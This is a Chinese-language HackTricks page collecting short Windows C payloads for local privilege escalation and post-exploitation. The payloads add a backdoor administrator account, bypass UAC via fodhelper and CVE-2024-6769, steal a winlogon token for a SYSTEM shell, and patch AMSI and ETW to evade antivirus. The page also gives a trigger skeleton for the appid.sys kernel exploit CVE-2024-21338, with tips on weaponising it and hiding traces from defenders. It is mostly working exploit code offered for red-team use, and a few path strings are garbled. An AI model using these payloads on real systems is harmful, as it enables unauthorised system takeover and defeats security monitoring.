# <span class="translation-source-anchor" id="windows-c-payloads"></span>Windows C 载荷

{{#include ../../banners/hacktricks-training.md}}

本页面汇集了**简短、独立的 C 代码片段**，适用于 Windows 本地提权或后渗透场景。每个载荷都力求**便于复制粘贴**，仅依赖 Windows API / C 运行库，并可使用 `i686-w64-mingw32-gcc`（x86）或 `x86_64-w64-mingw32-gcc`（x64）编译。

> ⚠️  这些载荷假设进程已经拥有执行操作所需的最低权限（例如 `SeDebugPrivilege`、`SeImpersonatePrivilege`，或用于绕过 UAC 的中等完整性上下文）。它们适用于**红队或 CTF 场景**，即利用漏洞已获得任意本机代码执行权限的情况。

---

## <span class="translation-source-anchor" id="add-local-administrator-user"></span>添加本地管理员用户

```c
// i686-w64-mingw32-gcc -s -O2 -o addadmin.exe addadmin.c
#include <stdlib.h>
int main(void) {
    system("net user hacker Hacker123! /add");
    system("net localgroup administrators hacker /add");
    return 0;
}
```

---

## <span class="translation-source-anchor" id="uac-bypass--fodhelperexe-registry-hijack-medium--high-integrity"></span>UAC 绕过 – `fodhelper.exe` 注册表劫持（中等 → 高完整性）
运行受信任的二进制文件 **`fodhelper.exe`** 时，它会查询下面的注册表路径，**且不会筛选 `DelegateExecute` 谓词**。攻击者在该项下植入命令后，即可绕过 UAC，*而无需*将文件写入磁盘。<sup>[[1]](#references)</sup>

*`fodhelper.exe` 查询的注册表路径*
```
HKCU\Software\Classes\ms-settings\Shell\Open\command
```
一个可弹出提升权限的 `cmd.exe` 的最简 PoC：

```c
// x86_64-w64-mingw32-gcc -municode -s -O2 -o uac_fodhelper.exe uac_fodhelper.c
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

int main(void) {
    HKEY hKey;
    const char *payload = "C:\\Windows\\System32\\cmd.exe"; // change to arbitrary command

    // 1. Create the vulnerable registry key
    if (RegCreateKeyExA(HKEY_CURRENT_USER,
        "Software\\Classes\\ms-settings\\Shell\\Open\\command", 0, NULL, 0,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        // 2. Set default value => our payload
        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)payload, (DWORD)strlen(payload) + 1);

        // 3. Empty "DelegateExecute" value = trigger (")
        RegSetValueExA(hKey, "DelegateExecute", 0, REG_SZ,
            (const BYTE*)"", 1);

        RegCloseKey(hKey);

        // 4. Launch auto-elevated binary
        system("fodhelper.exe");
    }
    return 0;
}
```
*已在 Windows 10 22H2 和 Windows 11 23H2（2025 年 7 月补丁）上测试。此绕过仍然有效，因为 Microsoft 尚未修复 `DelegateExecute` 路径中缺失的完整性检查。*

---

## <span class="translation-source-anchor" id="uac-bypass--activation-context-cache-poisoning-ctfmonexe-cve-2024-6769"></span>UAC 绕过 – 激活上下文缓存投毒（`ctfmon.exe`，CVE-2024-6769）
驱动器重映射 + 激活上下文缓存投毒仍可用于已打补丁的 Windows 10/11 版本，因为 `ctfmon.exe` 是以高完整性运行的受信任 UI 进程，它会从调用方模拟的 `C:` 驱动器中加载文件，并复用 `CSRSS` 已缓存的 DLL 重定向。利用过程如下：将 `C:` 重新指向攻击者控制的存储位置，放入木马化的 `msctf.dll`，启动 `ctfmon.exe` 以获得高完整性，然后让 `CSRSS` 缓存一个清单，将自动提升权限的二进制文件所用的 DLL 重定向（例如 `fodhelper.exe`），这样下次启动时，载荷就会被继承，且不会出现 UAC 提示。<sup>[[5]](#references)</sup>

实用工作流：
1. 准备一个伪造的 `%SystemRoot%\System32` 目录树，并复制计划劫持的合法二进制文件（通常是 `ctfmon.exe`）。
2. 使用 `DefineDosDevice(DDD_RAW_TARGET_PATH)` 在进程内重映射 `C:`，并保留 `DDD_NO_BROADCAST_SYSTEM`，使更改仅在本地生效。
3. 将 DLL 和清单放入伪造目录树，调用 `CreateActCtx/ActivateActCtx` 将清单推入激活上下文缓存，然后启动自动提升权限的二进制文件，使其解析重定向后的 DLL 并直接跳转到你的 shellcode。
4. 完成后，删除缓存项（`sxstrace ClearCache`）或重启，以清除攻击者留下的痕迹。

<details>
<summary>C - 伪造驱动器 + 清单投毒辅助工具（CVE-2024-6769）</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shlwapi.h>
#pragma comment(lib, "shlwapi.lib")

BOOL WriteWideFile(const wchar_t *path, const wchar_t *data) {
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD bytes = (DWORD)(wcslen(data) * sizeof(wchar_t));
    BOOL ok = WriteFile(h, data, bytes, &bytes, NULL);
    CloseHandle(h);
    return ok;
}

int wmain(void) {
    const wchar_t *stage = L"C:\\Users\\Public\\fakeC\\Windows\\System32";
    SHCreateDirectoryExW(NULL, stage, NULL);
    CopyFileW(L"C:\\Windows\\System32\\ctfmon.exe", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\ctfmon.exe", FALSE);
    CopyFileW(L".\\msctf.dll", L"C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll", FALSE);

    DefineDosDeviceW(DDD_RAW_TARGET_PATH | DDD_NO_BROADCAST_SYSTEM,
                     L"C:", L"\\??\\C:\\Users\\Public\\fakeC");

    const wchar_t manifest[] =
        L"<?xml version='1.0' encoding='UTF-8' standalone='yes'?>"
        L"<assembly xmlns='urn:schemas-microsoft-com:asm.v1' manifestVersion='1.0'>"
        L" <dependency><dependentAssembly>"
        L"  <assemblyIdentity name='Microsoft.Windows.Common-Controls' version='6.0.0.0'"
        L"   processorArchitecture='amd64' publicKeyToken='6595b64144ccf1df' language='*' />"
        L"  <file name='advapi32.dll' loadFrom='C:\\Users\\Public\\fakeC\\Windows\\System32\\msctf.dll' />"
        L" </dependentAssembly></dependency></assembly>";
    WriteWideFile(L"C:\\Users\\Public\\fakeC\\payload.manifest", manifest);

    ACTCTXW act = { sizeof(act) };
    act.lpSource = L"C:\\Users\\Public\\fakeC\\payload.manifest";
    ULONG_PTR cookie = 0;
    HANDLE ctx = CreateActCtxW(&act);
    ActivateActCtx(ctx, &cookie);

    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };
    CreateProcessW(L"C:\\Windows\\System32\\ctfmon.exe", NULL, NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, 2000);
    DefineDosDeviceW(DDD_REMOVE_DEFINITION, L"C:", L"\\??\\C:\\Users\\Public\\fakeC");
    return 0;
}
```

</details>

清理提示：获取 SYSTEM 权限后，测试时可运行 `sxstrace Trace -logfile %TEMP%\sxstrace.etl`，然后运行 `sxstrace Parse`——如果日志中出现了你的清单名称，防御者也能看到，因此每次运行都应更换路径。

---

## <span class="translation-source-anchor" id="spawn-system-shell-via-token-duplication-sedebugprivilege--seimpersonateprivilege"></span>通过令牌复制生成 SYSTEM shell（`SeDebugPrivilege` + `SeImpersonatePrivilege`）
如果当前进程同时拥有 **这两项**特权：`SeDebug` 和 `SeImpersonate`（许多服务帐户通常都拥有这两项特权），就可以从 `winlogon.exe` 窃取令牌并复制，然后启动一个提升权限的进程：

```c
// x86_64-w64-mingw32-gcc -O2 -o system_shell.exe system_shell.c -ladvapi32 -luser32
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

DWORD FindPid(const wchar_t *name) {
    PROCESSENTRY32W pe = { .dwSize = sizeof(pe) };
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    if (!Process32FirstW(snap, &pe)) return 0;
    do {
        if (!_wcsicmp(pe.szExeFile, name)) {
            DWORD pid = pe.th32ProcessID;
            CloseHandle(snap);
            return pid;
        }
    } while (Process32NextW(snap, &pe));
    CloseHandle(snap);
    return 0;
}

int wmain(void) {
    DWORD pid = FindPid(L"winlogon.exe");
    if (!pid) return 1;

    HANDLE hProc   = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    HANDLE hToken  = NULL, dupToken = NULL;

    if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken) &&
        DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupToken)) {

        STARTUPINFOW si = { .cb = sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };
        if (CreateProcessWithTokenW(dupToken, LOGON_WITH_PROFILE,
                L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL, CREATE_NEW_CONSOLE,
                NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }
    if (hProc) CloseHandle(hProc);
    if (hToken) CloseHandle(hToken);
    if (dupToken) CloseHandle(dupToken);
    return 0;
}
```
如需深入了解其工作原理，请参阅：

{{#ref}}
sedebug-+-seimpersonate-copy-token.md
{{#endref}}

---

## <span class="translation-source-anchor" id="in-memory-amsi--etw-patch-defence-evasion"></span>内存中修补 AMSI 和 ETW（防御规避）
大多数现代 AV/EDR 引擎依靠 **AMSI** 和 **ETW** 检查恶意行为。在当前进程中尽早修补这两个接口，可避免基于脚本的载荷（例如 PowerShell、JScript）被扫描。<sup>[[2]](#references)</sup>

```c
// gcc -o patch_amsi.exe patch_amsi.c -lntdll
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <stdio.h>

void Patch(BYTE *address) {
    DWORD oldProt;
    // mov eax, 0x80070057 ; ret  (AMSI_RESULT_E_INVALIDARG)
    BYTE patch[] = { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
    VirtualProtect(address, sizeof(patch), PAGE_EXECUTE_READWRITE, &oldProt);
    memcpy(address, patch, sizeof(patch));
    VirtualProtect(address, sizeof(patch), oldProt, &oldProt);
}

int main(void) {
    HMODULE amsi  = LoadLibraryA("amsi.dll");
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");

    if (amsi)  Patch((BYTE*)GetProcAddress(amsi,  "AmsiScanBuffer"));
    if (ntdll) Patch((BYTE*)GetProcAddress(ntdll, "EtwEventWrite"));

    MessageBoxA(NULL, "AMSI & ETW patched!", "OK", MB_OK);
    return 0;
}
```
*上述修补仅对当前进程有效；运行后再启动新的 PowerShell，它将不受 AMSI/ETW 检查。*

---

## <span class="translation-source-anchor" id="create-child-as-protected-process-light-ppl"></span>将子进程创建为受保护进程轻型版（PPL）
在创建子进程时，使用 `STARTUPINFOEX` + `PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL` 为其请求 PPL 保护级别。这是有文档说明的 API，只有当目标映像经过签名、符合所请求的签名者类别（Windows/WindowsLight/Antimalware/LSA/WinTcb）时，操作才会成功。<sup>[[3]](#references)[[4]](#references)</sup>

```c
// x86_64-w64-mingw32-gcc -O2 -o spawn_ppl.exe spawn_ppl.c
#include <windows.h>

int wmain(void) {
    STARTUPINFOEXW si = {0};
    PROCESS_INFORMATION pi = {0};
    si.StartupInfo.cb = sizeof(si);

    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 1, 0, &attrSize);
    si.lpAttributeList = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attrSize);
    InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attrSize);

    DWORD lvl = PROTECTION_LEVEL_ANTIMALWARE_LIGHT; // choose the desired level
    UpdateProcThreadAttribute(si.lpAttributeList, 0,
        PROC_THREAD_ATTRIBUTE_PROTECTION_LEVEL,
        &lvl, sizeof(lvl), NULL, NULL);

    if (!CreateProcessW(L"C\\\Windows\\\System32\\\notepad.exe", NULL, NULL, NULL, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi)) {
        // likely ERROR_INVALID_IMAGE_HASH (577) if the image is not properly signed for that level
        return 1;
    }
    DeleteProcThreadAttributeList(si.lpAttributeList);
    HeapFree(GetProcessHeap(), 0, si.lpAttributeList);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return 0;
}
```

最常用的级别：
- `PROTECTION_LEVEL_WINDOWS_LIGHT` (2)
- `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` (3)
- `PROTECTION_LEVEL_LSA_LIGHT` (4)

通过检查“保护”列，使用 Process Explorer/Process Hacker 验证结果。

---

## <span class="translation-source-anchor" id="local-service---kernel-via-appidsys-smart-hash-ioctl-0x22a018-cve-2024-21338"></span>通过 `appid.sys` 智能哈希（`IOCTL 0x22A018`，CVE-2024-21338）从 Local Service 提权至内核
`appid.sys` 会公开一个设备对象（`\\.\\AppID`）；当调用方以 `LOCAL SERVICE` 身份运行时，其智能哈希维护 IOCTL 会接受用户提供的函数指针；Lazarus 正利用这一点禁用 PPL 并加载任意驱动， 因此红队应准备好可直接用于实验室的触发程序。<sup>[[6]](#references)</sup>

操作说明：
- 你仍然需要一个 `LOCAL SERVICE` 令牌。使用 `SeImpersonatePrivilege` 从 `Schedule` 或 `WdiServiceHost` 窃取该令牌，然后在访问设备前进行模拟，以通过 ACL 检查。
- IOCTL `0x22A018` 需要一个包含两个回调指针（查询长度 + 读取函数）的结构体。将两者指向用户模式存根，用于构造令牌覆盖或映射 ring-0 原语；同时保持缓冲区为 RWX，以免 KernelPatchGuard 在利用链执行到一半时崩溃。
- 成功后，结束模拟并还原设备句柄；防御人员现在会查找异常的 `Device\\AppID` 句柄，因此一旦获取权限就立即关闭它。

<details>
<summary>C - 滥用 `appid.sys` 智能哈希的触发程序框架</summary>

```c
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <stdio.h>

typedef struct _APPID_SMART_HASH {
    ULONGLONG UnknownCtx[4];
    PVOID QuerySize;   // called first
    PVOID ReadBuffer;  // called with size returned above
    BYTE  Reserved[0x40];
} APPID_SMART_HASH;

DWORD WINAPI KernelThunk(PVOID ctx) {
    // map SYSTEM shellcode, steal token, etc.
    return 0;
}

int wmain(void) {
    HANDLE hDev = CreateFileW(L"\\\\.\\AppID", GENERIC_WRITE, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (hDev == INVALID_HANDLE_VALUE) {
        printf("[-] CreateFileW failed: %lu\n", GetLastError());
        return 1;
    }

    APPID_SMART_HASH in = {0};
    in.QuerySize = KernelThunk;
    in.ReadBuffer = KernelThunk;

    DWORD bytes = 0;
    if (!DeviceIoControl(hDev, 0x22A018, &in, sizeof(in), NULL, 0, &bytes, NULL)) {
        printf("[-] DeviceIoControl failed: %lu\n", GetLastError());
    }
    CloseHandle(hDev);
    return 0;
}
```

</details>

武器化构建的最小修正：使用 `VirtualAlloc` 映射一个 RWX 区段，将令牌复制存根复制到其中，设置 `KernelThunk = section`；一旦 `DeviceIoControl` 返回，即使在 PPL 下，你也应该已经获得 SYSTEM 权限。

---

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [第一篇：欢迎与无文件 UAC 绕过（fodhelper.exe / ms-settings DelegateExecute）](https://winscripting.blog/2017/05/12/first-entry-welcome-and-uac-bypass/)
- [2] [内存修补绕过 AMSI](https://rastamouse.me/memory-patching-amsi-bypass/)
- [3] [CreateProcessAsPPL – 最小化 PPL 进程启动器](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [4] [UpdateProcThreadAttribute 函数（Win32 应用）- Microsoft Learn](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-updateprocthreadattribute)
- [5] [全新漏洞利用链实现 Windows UAC 绕过](https://www.darkreading.com/vulnerabilities-threats/exploit-chain-windows-uac-bypass)
- [6] [Lazarus 与 FudModule Rootkit：借助管理员到内核级零日漏洞，突破 BYOVD](https://www.gendigital.com/blog/insights/research/lazarus-and-the-fudmodule-rootkit-beyond-byovd-with-an-admin-to-kernel-zero-day)

{{#include ../../banners/hacktricks-training.md}}
